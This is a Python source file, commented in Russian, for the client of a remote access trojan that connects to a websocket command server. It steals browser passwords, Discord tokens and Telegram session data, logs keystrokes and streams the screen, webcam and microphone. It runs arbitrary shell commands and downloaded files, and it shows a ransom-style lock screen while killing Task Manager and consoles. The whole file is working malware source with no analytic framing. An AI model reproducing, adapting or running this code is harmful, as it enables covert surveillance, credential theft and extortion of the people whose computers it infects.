import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io, queue, hashlib
from concurrent.futures import ThreadPoolExecutor

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import sqlite3
except ImportError: sqlite3 = None
try: import win32crypt
except ImportError: win32crypt = None
try: import keyboard
except ImportError: keyboard = None
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False

# ---------------------------------------------------------------------------
# КОНФИГ
# ---------------------------------------------------------------------------
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except Exception:
        return None

cfg = get_config()
if not cfg:
    sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

# ---------------------------------------------------------------------------
# ГЛОБАЛЬНОЕ СОСТОЯНИЕ
# ---------------------------------------------------------------------------
ws_conn = None
ws_loop = None
ws_lock = threading.Lock()

# Ограничиваем параллелизм — иначе ПК жертвы умрёт
EXECUTOR = ThreadPoolExecutor(max_workers=4, thread_name_prefix="agent")

# Стриминг — отдельные флаги, ОГРАНИЧЕННЫЕ fps и размер кадра
_stream_state = {
    "running": False,
    "fps": 8,
    "quality": 45,
    "maxw": 640,
    "last_send": 0.0,
    "frame_min_interval": 1.0 / 8.0,
}
_mic_running = False
_mic_stream = None
_cam_running = False
_cam_cap = None
_locker_window = None
_sound_state = True
_admin_mode = True

# Кейлоггер — хэндл хука и буфер
_kl_lock = threading.Lock()
_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)
_kl_last_flush = 0.0

# Очередь WS-отправок, чтобы не блокировать event loop
_ws_send_queue = queue.Queue(maxsize=200)
_ws_sender_thread = None

SCREAMER_IMG_B64 = ""  # оставил пустым — подставь свою, короче билд

# ---------------------------------------------------------------------------
# WS ОТПРАВКА — через очередь, не блокирует
# ---------------------------------------------------------------------------
def _ws_sender_worker():
    while True:
        try:
            item = _ws_send_queue.get(timeout=1.0)
        except queue.Empty:
            continue
        if item is None:
            break
        kind, payload = item
        try:
            with ws_lock:
                conn = ws_conn
                lp = ws_loop
            if conn is None or lp is None or not lp.is_running():
                continue
            fut = asyncio.run_coroutine_threadsafe(conn.send(payload), lp)
            # Не ждём бесконечно — 3 секунды
            fut.result(timeout=3.0)
        except Exception:
            pass

def _ensure_sender():
    global _ws_sender_thread
    if _ws_sender_thread is None or not _ws_sender_thread.is_alive():
        _ws_sender_thread = threading.Thread(target=_ws_sender_worker, daemon=True)
        _ws_sender_thread.start()

def send_ws_json(payload):
    _ensure_sender()
    try:
        data = json.dumps(payload, ensure_ascii=False)
    except Exception:
        return
    try:
        _ws_send_queue.put_nowait(("txt", data))
    except queue.Full:
        # Дропаем старейший пакет, если очередь переполнена
        try:
            _ws_send_queue.get_nowait()
            _ws_send_queue.put_nowait(("txt", data))
        except Exception:
            pass

def send_ws_bin(payload):
    _ensure_sender()
    try:
        _ws_send_queue.put_nowait(("bin", payload))
    except queue.Full:
        try:
            _ws_send_queue.get_nowait()
            _ws_send_queue.put_nowait(("bin", payload))
        except Exception:
            pass

# ---------------------------------------------------------------------------
# ЭФФЕКТЫ — с минимальным влиянием на систему
# ---------------------------------------------------------------------------
def effect_shake(duration=5):
    if sys.platform != "win32":
        return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd):
                    hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:  # не больше 30 окон
                    rect = ctypes.wintypes.RECT() if hasattr(ctypes, "wintypes") else None
                    if rect is None:
                        import ctypes.wintypes as wt
                        rect = wt.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(
                        hwnd,
                        rect.left + random.randint(-15, 15),
                        rect.top + random.randint(-15, 15),
                        rect.right - rect.left,
                        rect.bottom - rect.top,
                        True,
                    )
                time.sleep(0.1)
        except Exception:
            pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32":
        return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except Exception:
            pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32":
        return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except Exception:
            pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK:
        return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.",
                     font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            tk.Label(root, text="Сбор данных об ошибке... 0% завершено",
                     font=("Segoe UI", 14), fg="white", bg="#0078D7").pack(pady=20)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except Exception:
            pass
    threading.Thread(target=_show, daemon=True).start()

# ---------------------------------------------------------------------------
# СКРИМЕР
# ---------------------------------------------------------------------------
def run_screamer():
    if not HAVE_TK:
        return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            if winsound:
                try:
                    winsound.Beep(2500, 800)
                except Exception:
                    pass
            shown = False
            if HAVE_PIL and SCREAMER_IMG_B64.startswith("data:"):
                try:
                    b64 = SCREAMER_IMG_B64.split(",", 1)[1]
                    img = Image.open(io.BytesIO(base64.b64decode(b64)))
                    img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                    photo = ImageTk.PhotoImage(img)
                    lbl = tk.Label(root, image=photo, bg="black")
                    lbl.image = photo
                    lbl.pack(expand=True)
                    shown = True
                except Exception:
                    pass
            if not shown:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
            root.after(3000, root.destroy)
            root.mainloop()
        except Exception:
            pass
    threading.Thread(target=_show, daemon=True).start()

# ---------------------------------------------------------------------------
# ВИНЛОКЕР — упрощён, без keyboard.block_key (он глючит)
# ---------------------------------------------------------------------------
def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK:
        return
    if _locker_window and _locker_window.winfo_exists():
        _locker_window.deiconify()
        return

    unlocked = threading.Event()
    _locker_window = tk.Tk()
    _locker_window.title("LOCKER")
    _locker_window.configure(bg="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)

    def block_close(event=None):
        if not unlocked.is_set():
            _locker_window.attributes("-fullscreen", True)
            _locker_window.attributes("-topmost", True)
            return "break"

    _locker_window.protocol("WM_DELETE_WINDOW", block_close)
    _locker_window.bind("<Alt-F4>", block_close)

    frame = tk.Frame(_locker_window, bg="#000000")
    frame.place(relx=0.5, rely=0.5, anchor="center")

    tk.Label(frame, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"),
             fg="red", bg="#000000").pack(pady=(0, 20))
    tk.Label(frame, text=text, font=("Consolas", 14, "bold"), fg="#ff3333",
             bg="#000000", justify="left", wraplength=900).pack(pady=(0, 20))

    entry = tk.Entry(frame, font=("Consolas", 18, "bold"), width=30, justify="center",
                     bg="#0a0a0a", fg="#ff0000", insertbackground="#ff0000",
                     relief="flat", bd=10)
    entry.pack(pady=(0, 20))
    entry.focus_force()

    tk.Label(frame, text=f"Контакт: {tg_contact}", fg="#777777", bg="#000000",
             font=("Consolas", 14, "bold")).pack(pady=10)

    def check(_=None):
        if entry.get().strip() == password:
            unlocked.set()
            _finish()
        else:
            entry.delete(0, tk.END)

    entry.bind("<Return>", check)
    _locker_window.bind("<Return>", check)

    def _finish():
        try:
            if winsound:
                winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init():
                pygame.mixer.music.stop()
                pygame.mixer.quit()
        except Exception:
            pass
        try:
            _locker_window.destroy()
        except Exception:
            pass
        globals()["_locker_window"] = None

    def _taskkiller():
        # мягко: раз в секунду гасим диспетчер и консоли
        while not unlocked.is_set():
            try:
                if psutil:
                    for p in psutil.process_iter(["name"]):
                        n = (p.info.get("name") or "").lower()
                        if n in ("taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe", "processhacker.exe"):
                            try:
                                p.kill()
                            except Exception:
                                pass
            except Exception:
                pass
            time.sleep(1.0)

    threading.Thread(target=_taskkiller, daemon=True).start()

    def _alarm():
        base = os.path.dirname(os.path.abspath(sys.argv[0]))
        ap = os.path.join(base, "alarm.mp3")
        if os.path.exists(ap) and pygame:
            try:
                pygame.mixer.init()
                pygame.mixer.music.load(ap)
                pygame.mixer.music.set_volume(1.0)
                pygame.mixer.music.play(-1)
                unlocked.wait()
                return
            except Exception:
                pass
        if winsound:
            while not unlocked.is_set():
                try:
                    winsound.Beep(800, 180)
                    if unlocked.is_set():
                        break
                    winsound.Beep(1200, 180)
                except Exception:
                    pass
                time.sleep(0.1)

    threading.Thread(target=_alarm, daemon=True).start()
    _locker_window.mainloop()

def unlock_locker():
    global _locker_window
    if _locker_window and _locker_window.winfo_exists():
        try:
            _locker_window.destroy()
        except Exception:
            pass
        _locker_window = None

# ---------------------------------------------------------------------------
# ЗАЩИТА
# ---------------------------------------------------------------------------
def make_critical():
    if sys.platform != "win32":
        return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except Exception:
        pass

def disable_taskmgr():
    if not winreg:
        return
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер отключён."})
    except Exception:
        pass

def enable_taskmgr():
    if not winreg:
        return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер разблокирован."})
    except Exception:
        pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
    except Exception:
        pass
    os._exit(0)

# ---------------------------------------------------------------------------
# СТИЛЕР — с AES-GCM расшифровкой и правильной копией sqlite
# ---------------------------------------------------------------------------
def _read_browser_master_key(local_state_path):
    if not local_state_path or not os.path.exists(local_state_path):
        return None
    if win32crypt is None:
        return None
    try:
        with open(local_state_path, "r", encoding="utf-8", errors="ignore") as f:
            state = json.load(f)
        enc_key_b64 = state.get("os_crypt", {}).get("encrypted_key")
        if not enc_key_b64:
            return None
        enc_key = base64.b64decode(enc_key_b64)
        # срезаем "DPAPI" префикс
        if enc_key[:5] == b"DPAPI":
            enc_key = enc_key[5:]
        return win32crypt.CryptUnprotectData(enc_key, None, None, None, 0)[1]
    except Exception:
        return None

def _decrypt_v10(ciphertext, master_key):
    if ciphertext is None or master_key is None:
        return None
    try:
        if len(ciphertext) < 3 + 12 + 16:
            return None
        # v10/v11 префикс
        if ciphertext[:3] not in (b"v10", b"v11"):
            return None
        nonce = ciphertext[3:15]
        tag = ciphertext[-16:]
        data = ciphertext[15:-16]
        try:
            from Crypto.Cipher import AES
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(data, tag)
        except ImportError:
            # fallback: pycryptodomex / cryptography
            try:
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                return AESGCM(master_key).decrypt(nonce, data + tag, None)
            except Exception:
                return None
    except Exception:
        return None

def _copy_sqlite(src, dst):
    if sqlite3 is None:
        return False
    try:
        s = sqlite3.connect(src, timeout=5)
        d = sqlite3.connect(dst)
        s.backup(d)
        d.close()
        s.close()
        return True
    except Exception:
        # fallback: копируем файл + WAL + SHM
        try:
            shutil.copy2(src, dst)
            for ext in ("-wal", "-shm"):
                if os.path.exists(src + ext):
                    shutil.copy2(src + ext, dst + ext)
            return True
        except Exception:
            return False

def _collect_browser(name, user_data_dir):
    out = []
    login_db = os.path.join(user_data_dir, "Default", "Login Data")
    local_state = os.path.join(user_data_dir, "Local State")
    if not os.path.exists(login_db):
        return out
    master_key = _read_browser_master_key(local_state)
    tmp = os.path.join(tempfile.gettempdir(), f"l_{name}_{os.getpid()}.db")
    try:
        if not _copy_sqlite(login_db, tmp):
            return out
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc in cur.fetchall():
            if not user and not enc:
                continue
            plain = None
            # современные Chrome: v10/v11 AES-GCM
            if isinstance(enc, bytes) and enc[:3] in (b"v10", b"v11"):
                dec = _decrypt_v10(enc, master_key)
                if dec:
                    plain = dec.decode("utf-8", errors="ignore")
            elif isinstance(enc, bytes) and win32crypt:
                try:
                    plain = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                except Exception:
                    plain = None
            if plain:
                out.append(f"[{name}] {url} | {user} | {plain}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return out

def steal_all():
    lines = []
    lines.append("=== SYSTEM ===")
    lines.append(f"OS: {platform.system()} {platform.release()}")
    lines.append(f"User: {getpass.getuser()}")
    lines.append(f"Host: {socket.gethostname()}")
    if psutil:
        try:
            lines.append(f"CPU: {platform.processor()}")
            lines.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
        except Exception:
            pass

    browsers = {
        "Chrome":  os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
        "Edge":    os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        "Opera":   os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
        "Brave":   os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        "Yandex":  os.path.expandvars(r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
        "Vivaldi": os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\User Data"),
    }
    lines.append("\n=== BROWSER PASSWORDS ===")
    for name, path in browsers.items():
        if not path or not os.path.isdir(path):
            continue
        try:
            lines.extend(_collect_browser(name, path))
        except Exception:
            pass

    lines.append("\n=== DISCORD TOKENS ===")
    discord_dirs = [
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Local Storage\leveldb"),
    ]
    token_re = re.compile(r"(?:mfa\.[\w-]{84}|[\w-]{24,28}\.[\w-]{6,7}\.[\w-]{27,38})")
    for d in discord_dirs:
        if not os.path.isdir(d):
            continue
        for fn in os.listdir(d):
            if not (fn.endswith(".ldb") or fn.endswith(".log")):
                continue
            try:
                with open(os.path.join(d, fn), "r", errors="ignore") as f:
                    data = f.read()
                for m in token_re.finditer(data):
                    lines.append(f"Token: {m.group(0)}")
            except Exception:
                pass

    lines.append("\n=== TELEGRAM TDATA ===")
    tg = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if os.path.isdir(tg):
        try:
            zip_path = os.path.join(tempfile.gettempdir(), f"tg_{os.getpid()}.zip")
            shutil.make_archive(zip_path[:-4], "zip", tg)
            with open(zip_path, "rb") as f:
                b64 = base64.b64encode(f.read()).decode()
            # отправляем отдельным пакетом — может быть большой
            send_ws_json({"type": "file", "name": "tdata.zip", "b64": b64})
            lines.append(f"tdata archived: {os.path.getsize(zip_path)} bytes")
        except Exception as e:
            lines.append(f"tdata error: {e}")

    # Отправляем построчно, чтобы не рвать пакет
    chunk_size = 200
    full = "\n".join(lines)
    for i in range(0, len(full), chunk_size):
        send_ws_json({"type": "log", "text": full[i:i + chunk_size]})

# ---------------------------------------------------------------------------
# КЕЙЛОГГЕР — с рабочим стопом
# ---------------------------------------------------------------------------
def _kl_flush():
    global _kl_last_flush
    with _kl_lock:
        if not _kl_buffer:
            return
        batch = list(_kl_buffer)
        _kl_buffer.clear()
    text = "".join(batch)
    send_ws_json({"type": "log", "text": f"[KL] {text}"})

def _kl_worker():
    global _kl_last_flush
    while _kl_running:
        time.sleep(0.5)
        try:
            if time.time() - _kl_last_flush >= 1.0:
                _kl_last_flush = time.time()
                _kl_flush()
        except Exception:
            pass

def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    with _kl_lock:
        if _kl_running:
            return
        _kl_running = True
        _kl_buffer.clear()
    try:
        def _on_key(event):
            if not _kl_running:
                return
            try:
                with _kl_lock:
                    _kl_buffer.append(event.name)
                    # пробелы/энтеры разделяют
                    if event.name in ("space", "enter", "tab"):
                        _kl_buffer.append(" ")
            except Exception:
                pass
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        threading.Thread(target=_kl_worker, daemon=True).start()
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка запуска: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    with _kl_lock:
        if not _kl_running:
            send_ws_json({"type": "log", "text": "[KL] и так не запущен."})
            return
        _kl_running = False
        hook = _kl_hook
        _kl_hook = None
    # снимаем ИМЕННО наш хук, если можем
    if hook is not None and keyboard is not None:
        try:
            keyboard.unhook(hook)
        except Exception:
            try:
                keyboard.unhook_all()
            except Exception:
                pass
    # сбрасываем буфер принудительно
    try:
        _kl_flush()
    except Exception:
        pass
    with _kl_lock:
        _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен, буфер очищен."})

# ---------------------------------------------------------------------------
# СИСТЕМА
# ---------------------------------------------------------------------------
def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text":
                f"OS: {platform.system()} {platform.release()}\n"
                f"CPU: {platform.processor()}\n"
                f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text":
                f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(
                f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB"
                for p in psutil.disk_partitions() if p.fstype
            )
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try:
                    procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except Exception:
                    pass
            send_ws_json({"type": "proc_list", "client_id": CLIENT_ID, "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def run_file_b64(filename, b64data):
    try:
        path = os.path.join(tempfile.gettempdir(), filename)
        with open(path, "wb") as f:
            f.write(base64.b64decode(b64data))
        os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

# ---------------------------------------------------------------------------
# СТРИМИНГ — с backpressure и лимитом fps
# ---------------------------------------------------------------------------
def stream_screen():
    if not cv2 or not np:
        return
    try:
        import mss
    except ImportError:
        send_ws_json({"type": "log", "text": "pip install mss"})
        return
    if _stream_state["running"]:
        return
    _stream_state["running"] = True
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                img = np.array(sct.grab(mon))
                mw = _stream_state["maxw"]
                if img.shape[1] > mw:
                    r = mw / img.shape[1]
                    img = cv2.resize(img, (mw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                if not ok:
                    time.sleep(0.1)
                    continue
                # backpressure: если очередь забита — дропаем кадр
                if _ws_send_queue.qsize() < 30:
                    send_ws_bin(b"SCREEN:" + buf.tobytes())
                dt = time.time() - t0
                wait = _stream_state["frame_min_interval"] - dt
                if wait > 0:
                    time.sleep(wait)
    except Exception:
        pass
    finally:
        _stream_state["running"] = False

def stream_webcam():
    global _cam_running, _cam_cap
    if not cv2:
        return
    if _cam_running:
        return
    _cam_running = True
    _cam_cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    _cam_cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
    _cam_cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
    _cam_cap.set(cv2.CAP_PROP_FPS, 10)
    try:
        while _cam_running:
            ret, frame = _cam_cap.read()
            if not ret:
                time.sleep(0.1)
                continue
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 45])
            if ok and _ws_send_queue.qsize() < 20:
                send_ws_bin(b"WEBCAM:" + buf.tobytes())
            time.sleep(0.1)
    finally:
        try:
            _cam_cap.release()
        except Exception:
            pass
        _cam_cap = None
        _cam_running = False

def stream_mic():
    global _mic_running, _mic_stream
    if sd is None or np is None:
        return
    if _mic_running:
        return
    _mic_running = True

    def callback(indata, frames, time_info, status):
        if not _mic_running:
            return
        try:
            pcm = (indata * 32767).astype(np.int16).tobytes()
            if _ws_send_queue.qsize() < 40:
                send_ws_bin(b"MIC:" + pcm)
        except Exception:
            pass

    try:
        _mic_stream = sd.InputStream(
            channels=1, samplerate=44100, dtype="float32",
            callback=callback, blocksize=2048,
        )
        _mic_stream.start()
        while _mic_running:
            time.sleep(0.2)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] {e}"})
    finally:
        _mic_running = False
        try:
            if _mic_stream is not None:
                _mic_stream.stop()
                _mic_stream.close()
        except Exception:
            pass
        _mic_stream = None

# ---------------------------------------------------------------------------
# ОБРАБОТКА КОМАНД
# ---------------------------------------------------------------------------
def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        # переключаем кодовую страницу для корректного русского
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(
            full, shell=True, stderr=subprocess.STDOUT, timeout=15,
            creationflags=flags,
        )
        out = r.decode("utf-8", errors="replace")
        send_ws_json({"type": "log", "text": out})
    except subprocess.CalledProcessError as e:
        try:
            out = e.output.decode("utf-8", errors="replace")
            send_ws_json({"type": "log", "text": out})
        except Exception:
            pass
    except Exception:
        pass

def handle_command(cmd):
    global _admin_mode
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        threading.Thread(target=stream_screen, daemon=True).start()
    elif name == "stop_stream":
        _stream_state["running"] = False
    elif name == "start_mic":
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic":
        _mic_running = False
    elif name == "webcam_on":
        if not _cam_running:
            threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off":
        _cam_running = False

    elif name == "effect_shake":
        effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert":
        effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor":
        effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod":
        effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer":
        run_screamer()

    elif name == "sound_on":
        _sound_state = True
    elif name == "sound_off":
        _sound_state = False

    elif name == "admin_on":
        _admin_mode = True
    elif name == "admin_off":
        _admin_mode = False

    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")):
            url = "https://" + url
        webbrowser.open(url)

    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc":
        unlock_locker()

    elif name == "make_critical":
        make_critical()
    elif name == "disable_taskmgr":
        disable_taskmgr()
    elif name == "enable_taskmgr":
        enable_taskmgr()
    elif name == "kill_rat":
        kill_rat()
    elif name == "kill_client":
        os._exit(0)

    elif name == "steal_start":
        threading.Thread(target=steal_all, daemon=True).start()
    elif name == "kl_start":
        start_keylogger()
    elif name == "kl_stop":
        stop_keylogger()

    elif name.startswith("sys_"):
        sys_info(name)
    elif name == "kill_proc":
        kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()

    else:
        threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

# ---------------------------------------------------------------------------
# СОЕДИНЕНИЕ
# ---------------------------------------------------------------------------
async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    while True:
        try:
            async with websockets.connect(
                url, max_size=100 * 1024 * 1024, ssl=ssl_ctx,
                ping_interval=20, ping_timeout=20,
                open_timeout=15,
            ) as ws:
                ws_conn = ws
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d:
                                EXECUTOR.submit(handle_command, d["cmd"])
                        except Exception:
                            pass
        except Exception:
            pass
        finally:
            ws_conn = None
        await asyncio.sleep(3)

# ---------------------------------------------------------------------------
# ТОЧКА ВХОДА
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    # защита от повторного запуска
    if sys.platform == "win32":
        try:
            mtx = ctypes.windll.kernel32.CreateMutexW(None, False, f"Global\\agent_{CLIENT_ID}")
            if ctypes.windll.kernel32.GetLastError() == 183:  # ERROR_ALREADY_EXISTS
                sys.exit(0)
        except Exception:
            pass

    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True:
        time.sleep(3600)
